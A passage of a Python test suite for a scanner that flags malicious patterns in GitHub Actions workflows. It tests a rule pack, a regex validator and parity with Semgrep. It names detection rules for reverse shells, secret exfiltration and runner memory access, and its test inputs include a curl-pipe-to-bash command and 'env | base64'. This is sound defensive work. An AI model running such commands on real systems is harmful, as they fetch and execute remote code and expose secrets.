# Copyright (c) 2025 Igor Stepansky
# SPDX-License-Identifier: MIT

"""
The bundled rule pack: every rule loads, is well-formed, is exercised by a
positive and a negative fixture, and means the same thing to Semgrep as it
does to the built-in engine.

Fixture convention (``tests/fixtures/rules``): a comment line
``# ruleid: <id>[, <id>...]`` declares that a match of exactly those rules
STARTS on the next line. No match may start on any other line. Each rule
directory holds ``positive.yml``, ``negative.yml`` and optionally further
``positive-<name>.yml`` files.
"""

import json
import os
import random
import re
import shutil
import subprocess
import sys
import time
from pathlib import Path

import pytest
import yaml

from actchain import constants
from actchain.rules import bundled_rules_dir
from actchain.scanners import builtin
from actchain.scanners.base import ScannerError
from actchain.scanners.builtin import (
    MAX_FINDINGS_PER_RULE, MAX_STEPS_PER_START, BuiltinRulesScanner, check_regex_subset, load_rule_pack, parse_rule
)

FIXTURES = Path(__file__).parent / 'fixtures' / 'rules'
RULES = load_rule_pack()
RULE_IDS = [rule.rule_id for rule in RULES]
_ANNOTATION = re.compile(r'^\s*# ruleid: (.+?)\s*$')


def expected_matches(text):
    """(rule id, 1-based line) pairs declared by the annotations in a fixture."""
    expected = set()
    for index, line in enumerate(text.split('\n')):
        annotation = _ANNOTATION.match(line)
        if annotation:
            for rule_id in annotation.group(1).split(','):
                expected.add((rule_id.strip(), index + 2))
    return expected


def builtin_matches(text, scanner=None):
    """(rule id, line) -> column, as reported by the built-in engine."""
    report = (scanner or BuiltinRulesScanner()).scan_workflow(text, 'fixture.yml')
    assert 'error' not in report['results'], report['results'].get('error')
    return {(f['rule_id'], f['location']['line']): f['location']['column'] for f in report['results']['findings']}


def read_fixture(path):
    # Bytes, not text mode: line endings must reach the engine untouched.
    return path.read_bytes().decode('utf-8')


def all_fixture_files():
    return sorted(FIXTURES.rglob('*.yml'))


def positive_fixtures(rule_id):
    return sorted((FIXTURES / rule_id).glob('positive*.yml'))


def valid_rule(**overrides):
    rule = {
        'id': 'actchain-example',
        'message': 'Something was found.',
        'severity': 'WARNING',
        'languages': ['regex'],
        'metadata': {
            'title': 'Example',
            'actchain-severity': 'medium',
            'confidence': 'high',
            'recommendation': 'Fix it.',
        },
        'pattern-regex': '(?x) foo[ ]bar',
    }
    rule.update(overrides)
    return rule


def write_pack(directory, *rules, name='rules.yaml'):
    directory.mkdir(parents=True, exist_ok=True)
    (directory / name).write_text(yaml.safe_dump({'rules': list(rules)}), encoding='utf-8')
    return directory


class TestBundledPack:
    def test_pack_loads_and_is_a_reasonable_size(self):
        assert 8 <= len(RULES) <= 40

    def test_rule_ids_are_unique_and_well_formed(self):
        assert len(set(RULE_IDS)) == len(RULE_IDS)
        for rule_id in RULE_IDS:
            assert rule_id.startswith(constants.ACTCHAIN_RULE_PREFIX)
            assert re.fullmatch(r'[a-z0-9-]+', rule_id)
            # The OpenGrep adapter takes the last dot-separated segment of
            # Semgrep's check_id; a dot in the id would truncate it.
            assert '.' not in rule_id

    def test_rule_ids_do_not_collide_with_graph_check_rules(self):
        graph_ids = {value for name, value in vars(constants).items()
                     if name.startswith('RULE_') and isinstance(value, str)}
        assert not graph_ids & set(RULE_IDS)

    def test_one_rule_per_file_named_after_the_rule(self):
        files = sorted(p.name for p in bundled_rules_dir().iterdir() if p.is_file())
        assert files == sorted(f"{rule_id[len('actchain-'):]}.yaml" for rule_id in RULE_IDS)
        for rule in RULES:
            assert rule.source == f"{rule.rule_id[len('actchain-'):]}.yaml"

    def test_rule_files_are_matched_by_the_package_data_glob(self):
        # pyproject.toml ships "rules/*/*.yaml": only direct children with
        # that exact extension end up in the wheel.
        directory = bundled_rules_dir()
        assert directory.parent.name == 'rules'
        assert not [p for p in directory.iterdir() if p.is_dir() and p.name != '__pycache__']

    @pytest.mark.parametrize('rule', RULES, ids=RULE_IDS)
    def test_metadata_is_valid(self, rule):
        assert rule.severity in ('critical', 'high', 'medium', 'low')
        assert rule.confidence in ('high', 'medium', 'low')
        assert 10 <= len(rule.title) <= 80
        assert len(rule.message) >= 80
        assert len(rule.recommendation) >= 30
        assert rule.references and all(ref.startswith('https://') for ref in rule.references)
        assert isinstance(rule.malicious, bool)

    @pytest.mark.parametrize('rule', RULES, ids=RULE_IDS)
    def test_blocking_severities_are_not_low_confidence(self, rule):
        # high and critical block the pinning PR; malicious exits with code 2.
        if rule.severity in ('critical', 'high'):
            assert rule.confidence in ('high', 'medium')
        if rule.malicious:
            assert rule.severity in ('critical', 'high') and rule.confidence == 'high'

    @pytest.mark.parametrize('rule', RULES, ids=RULE_IDS)
    def test_rule_text_is_plain_ascii_without_control_characters(self, rule):
        for text in (rule.title, rule.message, rule.recommendation):
            assert all(' ' <= char <= '~' for char in text)

    def test_severity_confidence_and_malicious_flag_of_every_rule(self):
        # Severities follow a false-positive measurement on real workflows:
        # high and critical block the pinning pull request, so a rule that
        # fires on ordinary projects must not carry them. Changing a row
        # needs a new measurement, not just an edit here.
        table = {rule.rule_id[len('actchain-'):]: (rule.severity, rule.confidence, rule.malicious) for rule in RULES}
        assert table == {
            'checkout-token-readback': ('medium', 'medium', False),
            'cloud-metadata-access': ('medium', 'medium', False),
            'credential-file-access': ('medium', 'medium', False),
            'decoded-file-sourced': ('medium', 'medium', False),
            'encoded-payload-execution': ('high', 'high', False),
            'environment-exfiltration': ('high', 'high', False),
            'file-drop-or-tunnel-endpoint': ('medium', 'medium', False),
            'obfuscated-evaluation': ('high', 'medium', False),
            'oob-interaction-endpoint': ('high', 'high', False),
            'remote-script-execution': ('medium', 'high', False),
            'reverse-shell': ('critical', 'high', False),
            'runner-memory-access': ('critical', 'high', True),
            'runner-memory-reference': ('high', 'medium', False),
            'runner-process-inspection': ('medium', 'medium', False),
            'upload-to-ip-address': ('medium', 'medium', False),
        }

    def test_raw_files_declare_consistent_semgrep_severity(self):
        expected = {'critical': 'ERROR', 'high': 'ERROR', 'medium': 'WARNING', 'low': 'INFO'}
        for path in bundled_rules_dir().glob('*.yaml'):
            for raw in yaml.safe_load(path.read_text(encoding='utf-8'))['rules']:
                assert raw['severity'] == expected[raw['metadata']['actchain-severity']]
                assert raw['languages'] == ['regex']


class TestFixtures:
    def test_every_rule_has_fixtures_and_there_are_no_orphans(self):
        directories = sorted(p.name for p in FIXTURES.iterdir() if p.is_dir() and p.name.startswith('actchain-'))
        assert directories == sorted(RULE_IDS)
        for rule_id in RULE_IDS:
            assert (FIXTURES / rule_id / 'positive.yml').is_file()
            assert (FIXTURES / rule_id / 'negative.yml').is_file()

    @pytest.mark.parametrize('path', all_fixture_files(), ids=lambda p: f'{p.parent.name}/{p.name}')
    def test_fixture_is_valid_yaml_with_known_rule_ids(self, path):
        text = read_fixture(path)
        assert isinstance(yaml.safe_load(text), dict)
        assert {rule_id for rule_id, _ in expected_matches(text)} <= set(RULE_IDS)

    @pytest.mark.parametrize('rule_id', RULE_IDS)
    def test_positive_fixtures_match_exactly_the_annotated_lines(self, rule_id):
        for path in positive_fixtures(rule_id):
            text = read_fixture(path)
            expected = expected_matches(text)
            own = {pair for pair in expected if pair[0] == rule_id}
            assert len(own) >= 5, f"{path.name}: a positive fixture should exercise several forms of the rule"
            assert set(builtin_matches(text)) == expected, path.name

    @pytest.mark.parametrize('path', all_fixture_files(), ids=lambda p: f'{p.parent.name}/{p.name}')
    def test_no_fixture_reaches_the_findings_cap(self, path):
        # Beyond the cap the built-in engine stops listing lines, and the
        # comparison with Semgrep would no longer be line for line.
        per_rule = {}
        for rule_id, _ in expected_matches(read_fixture(path)):
            per_rule[rule_id] = per_rule.get(rule_id, 0) + 1
        assert all(count <= MAX_FINDINGS_PER_RULE for count in per_rule.values()), per_rule

    @pytest.mark.parametrize('rule_id', RULE_IDS)
    def test_negative_fixture_matches_no_rule_at_all(self, rule_id):
        text = read_fixture(FIXTURES / rule_id / 'negative.yml')
        assert expected_matches(text) == set()
        assert len(text.splitlines()) >= 8
        assert builtin_matches(text) == {}

    @pytest.mark.parametrize('name', ['workflow.yml', 'action.yml'])
    def test_realistic_benign_files_are_clean(self, name):
        assert builtin_matches(read_fixture(FIXTURES / 'benign' / name)) == {}

    def test_compromised_action_sample_is_detected(self):
        text = read_fixture(FIXTURES / 'samples' / 'compromised-action.yml')
        expected = expected_matches(text)
        assert set(builtin_matches(text)) == expected
        assert {rule_id for rule_id, _ in expected} >= {
            'actchain-runner-memory-access', 'actchain-runner-process-inspection',
            'actchain-environment-exfiltration', 'actchain-encoded-payload-execution'}
        flagged = [f for f in BuiltinRulesScanner().scan_workflow(text, 'a.yml')['results']['findings']
                   if f.get('malicious')]
        assert flagged and {f['rule_id'] for f in flagged} == {'actchain-runner-memory-access'}

    def test_annotation_lines_themselves_match_nothing(self):
        # Comments count as matches, so an annotation must never trigger a rule.
        text = '\n'.join(f'# ruleid: {rule_id}' for rule_id in RULE_IDS) + '\n'
        assert builtin_matches(text) == {}


class TestRegexSubset:
    @pytest.mark.parametrize('pattern', [
        '(?x) curl[ \\t]{1,4}[^\\n|;]{0,300}\\|[ ]{0,4}sh(?![\\w.-])',
        '(?x) (?<![\\w.-])(?:a|b)?c{3}',
        '(?x)\n    foo\n  | bar[#]baz\\#qux',
        '(?x) (?:ab|cd){8}',
        '(?x) (?:a{2}b)?c',
        '(?x) a(?=b{1,3})(?!c)(?<=a)(?<!x)',
        '(?x) [\\]\\[\\\\^-]',
        '(?x) \\$\\(\\)\\{\\}\\.\\*\\+\\?\\|\\^',
        '(?x) >[ ]([a-z]{2,20})[ ];[ ]sh[ ]\\1',
        '(?x) (a)(b)(c)(d)(e)(f)(g)(h)(i)\\9\\1',
        '(?x) (?:x(a|b))?c\\1',
        '(?x) [a #]b',
        '(?x) a{0,200}a{0,200}b',
    ])
    def test_accepts_patterns_inside_the_subset(self, pattern):
        check_regex_subset(pattern)
        parse_rule(valid_rule(**{'pattern-regex': pattern}), 'test.yaml')

    @pytest.mark.parametrize('pattern, reason', [
        ('foo', 'starting with'),
        ('(?i)foo', 'starting with'),
        ('(?x) a.b', 'differs between engines'),
        ('(?x) ^a', 'differs between engines'),
        ('(?x) a$', 'differs between engines'),
        ('(?x) a*', 'unbounded'),
        ('(?x) a+', 'unbounded'),
        ('(?x) a{2,}', 'bounded quantifier'),
        ('(?x) a{0,401}', 'bounds'),
        ('(?x) a{3,2}', 'bounds'),
        ('(?x) a{0}', 'bounds'),
        ('(?x) a{1,3}?', 'must directly follow'),
        ('(?x) a??', 'must directly follow'),
        ('(?x) a ?', 'must directly follow'),
        ('(?x) a {2}', 'must directly follow'),
        ('(?x) a|{2}', 'must directly follow'),
        ('(?x) (?:a{1,3}){2}', 'must not be a lookaround or contain a quantifier'),
        ('(?x) (?:(?:a?)b){2}', 'must not be a lookaround or contain a quantifier'),
        ('(?x) (?=a){2}', 'must not be a lookaround or contain a quantifier'),
        ('(?x) (?=a)?', 'must directly follow'),
        ('(?x) (?P<n>a)', 'only (?:...), (...) and lookaround'),
        ('(?x) (?<n>a)', 'only (?:...), (...) and lookaround'),
        ('(?x) (?>a)', 'only (?:...), (...) and lookaround'),
        ('(?x) (?i:a)', 'only (?:...), (...) and lookaround'),
        ('(?x) a(?i)b', 'only (?:...), (...) and lookaround'),
        ('(?x) (?#c)a', 'only (?:...), (...) and lookaround'),
        ('(?x) (a){2}', 'a capture group cannot be quantified'),
        ('(?x) (a)?b', 'must directly follow'),
        ('(?x) (?=(a))a', 'cannot be inside a lookaround'),
        ('(?x) (?:(a)b){2}', 'must not contain a capture group'),
        ('(?x) \\1(a)', 'does not refer to a capture group that has closed'),
        ('(?x) (a\\1)', 'does not refer to a capture group that has closed'),
        ('(?x) (a)\\2', 'does not refer to a capture group that has closed'),
        ('(?x) ' + '(a)' * 10, 'more than 9 capture groups'),
        ('(?x) (?:a|aa){1,400}b', 'must start with different characters'),
        ('(?x) (?:a|a){1,400}b', 'must start with different characters'),
        ('(?x) (?:(?:a|b)|(?:a|c)){1,400}d', 'must start with different characters'),
        ('(?x) (?:[ab]c|[bd]e){2}', 'must start with different characters'),
        ('(?x) (?:a|\\bc){2}', 'must start with a character or class'),
        ('(?x) (?:|a){1,400}b', 'empty alternative'),
        ('(?x) (?:a|)b', 'empty alternative'),
        ('(?x) a||b', 'empty alternative'),
        ('(?x) a{0,400}a{0,400}a{0,400}a{0,400}b', 'backtrack too much'),
        ('(?x) [^\\n]{0,400}x[^\\n]{0,400}y[^\\n]{0,400}z', 'backtrack too much'),
        ('(?x) x(?:[^\\n]{0,60}y)?(?:[^\\n]{0,60}y)?(?:[^\\n]{0,60}y)?z', 'backtrack too much'),
        ('(?x) [a&&b]', '&& inside a character class'),
        ('(?x) [a||b]', '|| inside a character class'),
        ('(?x) [a~~b]', '~~ inside a character class'),
        ('(?x) [a--b]', '-- inside a character class'),
        ('(?x) [a-\\d]', 'must end with a single, higher character'),
        ('(?x) [\\d-z]', 'must start with a single character'),
        ('(?x) [z-a]', 'must end with a single, higher character'),
        ('(?x) (?:a', 'unbalanced ('),
        ('(?x) a)', 'unbalanced )'),
        ('(?x) a\\1', 'does not refer to a capture group'),
        ('(?x) \\Aa', 'escape'),
        ('(?x) a\\Z', 'escape'),
        ('(?x) \\x41', 'escape'),
        ('(?x) \\p{L}', 'escape'),
        ('(?x) \\Qa\\E', 'escape'),
        ('(?x) \\ha', 'escape'),
        ('(?x) \\Ra', 'escape'),
        ('(?x) a\\', 'dangling'),
        ('(?x) [[:alpha:]]', 'inside a character class'),
        ('(?x) [a\\b]', 'inside a character class'),
        ('(?x) []a]', 'empty character class'),
        ('(?x) [^]a]', 'empty character class'),
        ('(?x) [abc', 'unterminated'),
        ('(?x) a]', 'unescaped ]'),
        ('(?x) a}', 'unescaped }'),
        ('(?x) a{x}', 'bounded quantifier'),
        ('(?x) a # comment', '# must be escaped'),
        ('(?x) café', 'printable ASCII'),
        ('(?x) [é]', 'printable ASCII'),
        ('(?x) a\x00b', 'printable ASCII'),
        ('(?x) a\r\nb', 'printable ASCII'),
        ('(?x) ' + 'a' * 9000, 'longer than'),
    ])
    def test_rejects_constructs_outside_the_subset(self, pattern, reason):
        with pytest.raises(ScannerError, match=re.escape(reason)):
            check_regex_subset(pattern)
        with pytest.raises(ScannerError, match='actchain-example'):
            parse_rule(valid_rule(**{'pattern-regex': pattern}), 'test.yaml')

    def test_rejects_non_string_pattern(self):
        for pattern in (None, 7, ['(?x) a'], {'regex': 'a'}):
            with pytest.raises(ScannerError):
                check_regex_subset(pattern)

    def test_rejects_pattern_that_matches_the_empty_string(self):
        with pytest.raises(ScannerError, match='empty string'):
            parse_rule(valid_rule(**{'pattern-regex': '(?x) a?'}), 'test.yaml')

    def test_rejects_pattern_python_cannot_compile(self):
        # Variable-width lookbehind: inside the lexical subset, valid in
        # PCRE2, but not in Python's re.
        with pytest.raises(ScannerError, match='does not compile'):
            parse_rule(valid_rule(**{'pattern-regex': '(?x) (?<=ab|c)d'}), 'test.yaml')

    @pytest.mark.parametrize('rule', RULES, ids=RULE_IDS)
    def test_bundled_patterns_are_inside_the_subset(self, rule):
        check_regex_subset(rule.pattern)
        assert 0 < rule.work_bound <= MAX_STEPS_PER_START

    def test_backreference_requires_the_same_text_again(self):
        pattern = '(?x) >[ ]([a-z]{2,20})[ ];[ ]sh[ ]\\1(?![a-z])'
        rule = parse_rule(valid_rule(**{'pattern-regex': pattern}), 'test.yaml')
        assert rule.regex.search('x > run ; sh run')
        assert not rule.regex.search('x > run ; sh other')
        assert not rule.regex.search('x > run ; sh runner')


def _count_tests(tree, text, start, limit):
    """
    Character tests a plain backtracking matcher needs to try EVERY way of
    matching the parsed pattern at one start position (None above ``limit``).
    """
    used = [0]

    class Exhausted(Exception):
        pass

    def tick():
        used[0] += 1
        if used[0] > limit:
            raise Exhausted()

    def run(node, i, then):
        kind = node.kind
        if kind == builtin._SET:
            tick()
            if i < len(text) and node.mask >> min(ord(text[i]), 128) & 1:
                return then(i + 1)
            return False
        if kind == builtin._EDGE:
            tick()
            return then(i)
        if kind == builtin._LOOK:
            found = run(node.items[0], i, lambda j: True)
            return then(i) if found == bool(node.mask) else False
        if kind == builtin._SEQ:
            def chain(index, j):
                if index == len(node.items):
                    return then(j)
                return run(node.items[index], j, lambda k: chain(index + 1, k))
            return chain(0, i)
        if kind == builtin._ALT:
            return any(run(item, i, then) for item in node.items)
        assert kind == builtin._REP

        def repeat(count, j):
            if count < node.high and run(node.items[0], j, lambda k: k > j and repeat(count + 1, k)):
                return True
            return then(j) if count >= node.low else False
        return repeat(0, i)

    def never(_):
        tick()
        return False

    try:
        run(tree, start, never)
    except Exhausted:
        return None
    return used[0]


def _random_pattern(rng, depth=0):
    parts = []
    for _ in range(rng.randint(1, 4)):
        roll = rng.random()
        if roll < 0.45 or depth >= 2:
            piece = rng.choice(['a', 'b', 'c', '[ab]', '[bc]', '[^a\\n]', '[^\\n]', '[abc]'])
            roll = rng.random()
            if roll < 0.2:
                piece += '?'
            elif roll < 0.5:
                low = rng.randint(0, 3)
                piece += '{%d,%d}' % (low, low + rng.randint(1, 6))
        elif roll < 0.8:
            piece = '(?:' + '|'.join(_random_pattern(rng, depth + 1) for _ in range(rng.randint(1, 3))) + ')'
            roll = rng.random()
            if roll < 0.4:
                piece += '?'
            elif roll < 0.6:
                piece += '{%d,%d}' % (rng.randint(0, 2), rng.randint(2, 5))
        elif roll < 0.93:
            piece = rng.choice(['(?=', '(?!']) + _random_pattern(rng, depth + 1) + ')'
        else:
            piece = '\\b'
        parts.append(piece)
    return ''.join(parts)


class TestWorkBound:
    """The validator's promise: an accepted pattern does a bounded amount of work per start position."""

    def test_bound_grows_with_the_backtracking_a_pattern_allows(self):
        def bound(pattern):
            return builtin._analyse(pattern)[0]
        assert bound('(?x) abc') < 10
        # Nothing to give back: what follows cannot start with what was consumed.
        assert bound('(?x) a{0,400}b') < 1000
        # Each length of the first repetition retries the second.
        assert bound('(?x) a{0,400}a{0,400}b') > 100_000
        assert bound('(?x) a{0,400}a{0,400}a{0,400}b') > 10_000_000
        assert bound('(?x) (?:ab|cd){1,400}e') < 5000

    def test_bound_holds_against_an_exhaustive_matcher(self):
        # Random patterns inside the subset, inputs made of the characters
        # they look for: the tests really performed never exceed the bound.
        rng = random.Random(20260)
        texts = ['a' * 40, 'b' * 40, 'c' * 40, 'ab' * 20, 'ba' * 20, 'abc' * 14, 'aab' * 14, 'cb' * 20, 'abcb' * 10]
        texts += [''.join(rng.choice('abc') for _ in range(40)) for _ in range(4)]
        checked = 0
        for _ in range(2500):
            pattern = '(?x)' + _random_pattern(rng)
            try:
                tree = builtin._SubsetParser(pattern).parse()
            except ScannerError:
                continue
            bound = builtin._bound(tree, builtin._PATTERN_END)[0]
            if bound > 100_000:
                continue
            checked += 1
            for text in texts:
                for start in (0, 1, 2):
                    used = _count_tests(tree, text, start, bound)
                    assert used is not None, f"{pattern!r} on {text[:12]!r}: more than the bound of {bound} tests"
        assert checked > 200

    @pytest.mark.parametrize('pattern, text', [
        ('(?x) a{0,200}a{0,200}b', 'a' * 3000),
        ('(?x) x[^\\n]{0,150}y[^\\n]{0,150}z', 'xy' * 1500),
        ('(?x) (?:ab|cd){1,400}e', 'abcd' * 750),
        ('(?x) (?:ab?)?(?:ab?)?(?:ab?)?(?:ab?)?(?:ab?)?(?:ab?)?(?:ab?)?(?:ab?)?c', 'ab' * 1500),
    ])
    def test_accepted_worst_cases_match_in_bounded_time(self, pattern, text):
        rule = parse_rule(valid_rule(**{'pattern-regex': pattern}), 'test.yaml')
        start = time.perf_counter()
        assert list(rule.regex.finditer(text)) == []
        assert time.perf_counter() - start < 10.0


class TestRuleSubset:
    def test_valid_rule_parses(self):
        rule = parse_rule(valid_rule(), 'test.yaml')
        assert (rule.rule_id, rule.severity, rule.confidence, rule.malicious) == (
            'actchain-example', 'medium', 'high', False)
        assert rule.references == ()

    @pytest.mark.parametrize('key, value', [
        ('patterns', [{'pattern-regex': 'a'}, {'pattern-not-regex': 'b'}]),
        ('pattern-either', [{'pattern-regex': 'a'}]),
        ('pattern', 'foo(...)'),
        ('pattern-not-regex', 'b'),
        ('pattern-inside', 'x'),
        ('paths', {'include': ['*.yml']}),
        ('options', {'generic_ellipsis_max_span': 0}),
        ('fix', 'replacement'),
        ('fix-regex', {'regex': 'a', 'replacement': 'b'}),
        ('min-version', '1.0.0'),
        ('mode', 'taint'),
        ('unknown-key', 1),
    ])
    def test_rejects_keys_outside_the_subset(self, key, value):
        with pytest.raises(ScannerError, match='unsupported key'):
            parse_rule(valid_rule(**{key: value}), 'test.yaml')

    @pytest.mark.parametrize('key', ['message', 'severity', 'languages', 'metadata', 'pattern-regex'])
    def test_rejects_missing_keys(self, key):
        rule = valid_rule()
        del rule[key]
        with pytest.raises(ScannerError, match='missing key'):
            parse_rule(rule, 'test.yaml')

    @pytest.mark.parametrize('rule_id', [
        None, 7, '', 'example', 'actchain-', 'actchain-Example', 'actchain-a.b', 'actchain-a_b',
        'actchain-a--b', 'actchain-a-', 'ACTCHAIN-a', 'actchain-a\n', 'actchain-' + 'a' * 100,
        'rules.actchain-example',
    ])
    def test_rejects_malformed_ids(self, rule_id):
        with pytest.raises(ScannerError, match='rule id'):
            parse_rule(valid_rule(id=rule_id), 'test.yaml')

    @pytest.mark.parametrize('languages', [['yaml'], ['generic'], ['regex', 'yaml'], 'regex', [], None])
    def test_rejects_other_languages(self, languages):
        with pytest.raises(ScannerError, match='languages'):
            parse_rule(valid_rule(languages=languages), 'test.yaml')

    @pytest.mark.parametrize('change, message', [
        ({'actchain-severity': 'severe'}, 'actchain-severity'),
        ({'actchain-severity': 'HIGH'}, 'actchain-severity'),
        ({'actchain-severity': 'high'}, 'severity must be ERROR'),
        ({'actchain-severity': 'low'}, 'severity must be INFO'),
        ({'confidence': 'certain'}, 'confidence'),
        ({'malicious': 'yes'}, 'malicious'),
        ({'malicious': 1}, 'malicious'),
        ({'malicous': True}, 'unknown metadata key'),
        ({'severity': 'critical'}, 'unknown metadata key'),
        ({'references': 'https://example.com'}, 'references'),
        ({'references': ['ftp://example.com']}, 'references'),
        ({'references': ['https://example.com/a b']}, 'references'),
        ({'references': ['https://example.com'] * 11}, 'references'),
        ({'title': ''}, 'title'),
        ({'title': 'x' * 201}, 'title'),
        ({'recommendation': None}, 'recommendation'),
        ({'category': 7}, 'category'),
    ])
    def test_rejects_invalid_metadata(self, change, message):
        rule = valid_rule()
        rule['metadata'] = {**rule['metadata'], **change}
        with pytest.raises(ScannerError, match=message):
            parse_rule(rule, 'test.yaml')

    @pytest.mark.parametrize('key', ['title', 'actchain-severity', 'confidence', 'recommendation'])
    def test_rejects_missing_metadata(self, key):
        rule = valid_rule()
        rule['metadata'] = {k: v for k, v in rule['metadata'].items() if k != key}
        with pytest.raises(ScannerError, match='missing metadata'):
            parse_rule(rule, 'test.yaml')

    def test_rejects_non_mapping_rule_and_metadata(self):
        with pytest.raises(ScannerError, match='must be a mapping'):
            parse_rule(['id', 'x'], 'test.yaml')
        with pytest.raises(ScannerError, match='metadata must be a mapping'):
            parse_rule(valid_rule(metadata=['title']), 'test.yaml')

    def test_rejects_empty_message(self):
        with pytest.raises(ScannerError, match='message'):
            parse_rule(valid_rule(message='   '), 'test.yaml')

    @pytest.mark.parametrize('field', ['message', 'title', 'recommendation'])
    def test_rejects_dollar_in_text_semgrep_would_interpolate(self, field):
        rule = valid_rule()
        if field == 'message':
            rule['message'] = 'Found $1 here.'
        else:
            rule['metadata'] = {**rule['metadata'], field: 'Remove $NAME now.'}
        with pytest.raises(ScannerError, match=re.escape("must not contain '$'")):
            parse_rule(rule, 'test.yaml')

    def test_malicious_flag_and_references_are_carried(self):
        rule = valid_rule(severity='ERROR')
        rule['metadata'] = {**rule['metadata'], 'actchain-severity': 'critical', 'malicious': True,
                            'references': ['https://example.com/advisory']}
        parsed = parse_rule(rule, 'test.yaml')
        assert parsed.malicious is True
        assert parsed.references == ('https://example.com/advisory',)


class TestPackLoading:
    def test_loads_a_custom_directory(self, tmp_path):
        rules = load_rule_pack(write_pack(tmp_path / 'pack', valid_rule(), valid_rule(id='actchain-other')))
        assert [rule.rule_id for rule in rules] == ['actchain-example', 'actchain-other']

    def test_one_bad_rule_rejects_the_whole_pack(self, tmp_path):
        pack = write_pack(tmp_path / 'pack', valid_rule(), valid_rule(id='actchain-other', pattern='x'))
        with pytest.raises(ScannerError, match='actchain-other'):
            load_rule_pack(pack)
        with pytest.raises(ScannerError):
            BuiltinRulesScanner(rules_dir=pack)

    def test_duplicate_ids_are_rejected_across_files(self, tmp_path):
        pack = write_pack(tmp_path / 'pack', valid_rule(), name='a.yaml')
        write_pack(pack, valid_rule(), name='b.yaml')
        with pytest.raises(ScannerError, match='duplicate rule id'):
            load_rule_pack(pack)

    def test_missing_and_empty_directories_are_errors(self, tmp_path):
        with pytest.raises(ScannerError, match='not found'):
            load_rule_pack(tmp_path / 'absent')
        (tmp_path / 'empty').mkdir()
        with pytest.raises(ScannerError, match='no rule files'):
            load_rule_pack(tmp_path / 'empty')

    @pytest.mark.parametrize('content, message', [
        ('rules: []\n', 'contains no rules'),
        ('rules:\n  - [unclosed\n', 'cannot read rule file'),
        ('- id: actchain-example\n', "top-level key, 'rules'"),
        ('rules: {}\n', "top-level key, 'rules'"),
        ('rules: []\nextra: 1\n', "top-level key, 'rules'"),
        ('', "top-level key, 'rules'"),
        ('rules:\n  - just-a-string\n', 'must be a mapping'),
    ])
    def test_malformed_files_are_errors(self, tmp_path, content, message):
        pack = tmp_path / 'pack'
        pack.mkdir()
        (pack / 'bad.yaml').write_text(content, encoding='utf-8')
        with pytest.raises(ScannerError, match=message):
            load_rule_pack(pack)

    def test_invalid_utf8_file_is_an_error(self, tmp_path):
        pack = tmp_path / 'pack'
        pack.mkdir()
        (pack / 'bad.yaml').write_bytes(b'rules:\n  - id: "\xff\xfe"\n')
        with pytest.raises(ScannerError, match='cannot read rule file'):
            load_rule_pack(pack)

    def test_oversized_file_is_an_error(self, tmp_path):
        pack = write_pack(tmp_path / 'pack', valid_rule())
        with (pack / 'rules.yaml').open('a', encoding='utf-8') as handle:
            handle.write('#' + 'x' * (300 * 1024) + '\n')
        with pytest.raises(ScannerError, match='larger than'):
            load_rule_pack(pack)

    def test_rule_files_semgrep_would_load_but_this_engine_would_not_are_errors(self, tmp_path):
        pack = write_pack(tmp_path / 'pack', valid_rule())
        write_pack(pack, valid_rule(id='actchain-hidden'), name='extra.yml')
        with pytest.raises(ScannerError, match='only .yaml files.*extra.yml'):
            load_rule_pack(pack)

    def test_subdirectory_semgrep_would_descend_into_is_an_error(self, tmp_path):
        pack = write_pack(tmp_path / 'pack', valid_rule())
        write_pack(pack / 'more', valid_rule(id='actchain-hidden'))
        with pytest.raises(ScannerError, match='only .yaml files.*more'):
            load_rule_pack(pack)

    @pytest.mark.parametrize('content', [
        'rules:\n  - id: actchain-example\n    id: actchain-other\n',
        'rules: []\nrules: []\n',
        'rules:\n  - id: actchain-example\n    metadata:\n      malicious: false\n      malicious: true\n',
    ])
    def test_repeated_key_is_an_error(self, tmp_path, content):
        pack = tmp_path / 'pack'
        pack.mkdir()
        (pack / 'bad.yaml').write_text(content, encoding='utf-8')
        with pytest.raises(ScannerError, match='duplicate key'):
            load_rule_pack(pack)

    def test_yaml_tags_cannot_execute_code(self, tmp_path):
        pack = tmp_path / 'pack'
        pack.mkdir()
        (pack / 'bad.yaml').write_text('rules: !!python/object/apply:os.system ["echo hi"]\n', encoding='utf-8')
        with pytest.raises(ScannerError, match='cannot read rule file'):
            load_rule_pack(pack)

    def test_too_many_rules_is_an_error(self, tmp_path, monkeypatch):
        monkeypatch.setattr(builtin, '_MAX_RULES', 2)
        pack = write_pack(tmp_path / 'pack', *[valid_rule(id=f'actchain-r{i}') for i in range(3)])
        with pytest.raises(ScannerError, match='more than 2 rules'):
            load_rule_pack(pack)


# ---------------------------------------------------------------------------
# Engine parity: the real Semgrep must agree with the built-in engine.
# ---------------------------------------------------------------------------

def find_semgrep():
    for name in ('semgrep', 'opengrep'):
        found = shutil.which(name)
        if found:
            return found
        # A virtualenv's scripts directory is not on PATH when its
        # interpreter is invoked by absolute path.
        for candidate in (Path(sys.executable).parent / name, Path(sys.executable).parent / f'{name}.exe'):
            if candidate.is_file():
                return str(candidate)
    return None


def run_semgrep(executable, rules_dir, target_dir):
    """Run the engine; return ({(relative path, rule id, line): min column}, scanned paths)."""
    env = dict(os.environ, SEMGREP_SEND_METRICS='off', PYTHONUTF8='1', NO_COLOR='1')
    command = [executable, 'scan', '--config', str(rules_dir), '--json', '--metrics=off',
               '--disable-version-check', '--disable-nosem', '--no-git-ignore', str(target_dir)]
    try:
        result = subprocess.run(command, capture_output=True, text=True, encoding='utf-8', errors='replace',
                                timeout=600, env=env, cwd=str(target_dir))
    except OSError as e:
        pytest.skip(f"semgrep is installed but could not be started: {e}")
    assert result.returncode == 0, f"semgrep failed ({result.returncode}): {result.stderr[-2000:]}"
    output = json.loads(result.stdout)
    assert output.get('errors') == [], output.get('errors')

    def relative(path):
        resolved = Path(path) if Path(path).is_absolute() else target_dir / path
        return resolved.resolve().relative_to(target_dir.resolve()).as_posix()

    matches = {}
    for item in output['results']:
        key = (relative(item['path']), item['check_id'].rsplit('.', 1)[-1], item['start']['line'])
        matches[key] = min(matches.get(key, item['start']['col']), item['start']['col'])
    return matches, {relative(path) for path in output['paths']['scanned']}


PIPE_TO_SHELL = 'curl -fsSL https://example.com/install.sh | bash'

# Inputs on which two regex engines are most likely to disagree.
EDGE_CASES = {
    'crlf.yml': ('steps:\r\n  - run: |\r\n      echo one\r\n      ' + PIPE_TO_SHELL + '\r\n'
                 '      git config http.https://github.com/.extraheader\r\n      env | base64\r\n'),
